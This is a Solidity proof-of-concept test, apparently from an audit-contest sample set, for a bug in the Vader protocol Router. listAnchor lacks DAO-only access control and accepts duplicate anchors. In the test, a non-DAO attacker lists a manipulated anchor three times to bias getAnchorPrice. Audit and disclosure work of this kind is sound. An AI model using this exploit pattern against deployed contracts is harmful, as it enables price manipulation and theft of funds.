// SPDX-License-Identifier: MIT
// sample_id: ac_code4rena/2021-04-vader__M11
// Bug: Router.listAnchor (in M11_Pools.sol:2695) lacks onlyDAO access control and allows duplicate anchors.
// Test shows an unauthorized attacker listing a manipulated anchor 3 times to bias getAnchorPrice.
pragma solidity 0.8.3;

import "../../contracts/code4rena/2021-04-vader/M11_Pools.sol";

interface Vm {
    function prank(address msgSender) external;
}

contract MockVader {
    address public UTILS;
    address public DAO;

    constructor(address _utils, address _dao) {
        UTILS = _utils;
        DAO = _dao;
    }
}

contract MockPools {
    mapping(address => bool) public isAnchor;

    function setAnchor(address token, bool status) external {
        isAnchor[token] = status;
    }
}

contract MockUtils {
    mapping(address => uint256) public prices;

    function setPrice(address token, uint256 price) external {
        prices[token] = price;
    }

    function calcValueInBase(address token, uint256) external view returns (uint256) {
        return prices[token];
    }

    function sortArray(uint256[] memory array) external pure returns (uint256[] memory) {
        uint256 l = array.length;
        for (uint256 i = 0; i < l; i++) {
            for (uint256 j = i + 1; j < l; j++) {
                if (array[i] > array[j]) {
                    uint256 temp = array[i];
                    array[i] = array[j];
                    array[j] = temp;
                }
            }
        }
        return array;
    }
}

contract Pools_poc {
    bool public constant IS_TEST = true;
    Vm constant vm = Vm(address(uint160(uint256(keccak256("hevm cheat code")))));

    Router router;
    MockVader vader;
    MockPools pools;
    MockUtils utils;

    address dao = address(0xDA0);
    address attacker = address(0xBAD);
    address legitAnchor1 = address(0xA1);
    address legitAnchor2 = address(0xA2);
    address badAnchor = address(0xBAD1);

    function setUp() public {
        utils = new MockUtils();
        vader = new MockVader(address(utils), dao);
        pools = new MockPools();

        router = new Router();
        router.init(address(vader), address(0x5555), address(pools));

        pools.setAnchor(legitAnchor1, true);
        pools.setAnchor(legitAnchor2, true);
        pools.setAnchor(badAnchor, true);

        utils.setPrice(legitAnchor1, 1e18);
        utils.setPrice(legitAnchor2, 1e18);
        utils.setPrice(badAnchor, 1000e18);

        // DAO lists two legitimate anchors at 1e18
        vm.prank(dao);
        router.listAnchor(legitAnchor1);
        vm.prank(dao);
        router.listAnchor(legitAnchor2);
    }

    function test_listAnchor_biasesAnchorPrice() public {
        require(attacker != router.DAO(), "attacker must not be DAO");

        // Attacker (not DAO) lists badAnchor 3 times to fill the 5-slot median array
        vm.prank(attacker);
        router.listAnchor(badAnchor);
        vm.prank(attacker);
        router.listAnchor(badAnchor);
        vm.prank(attacker);
        router.listAnchor(badAnchor);

        require(router.arrayAnchors(2) == badAnchor, "badAnchor not added");
        require(router.arrayAnchors(4) == badAnchor, "duplicate badAnchor not added");
        require(router.getAnchorPrice() == 1000e18, "anchor price not biased");
    }
}
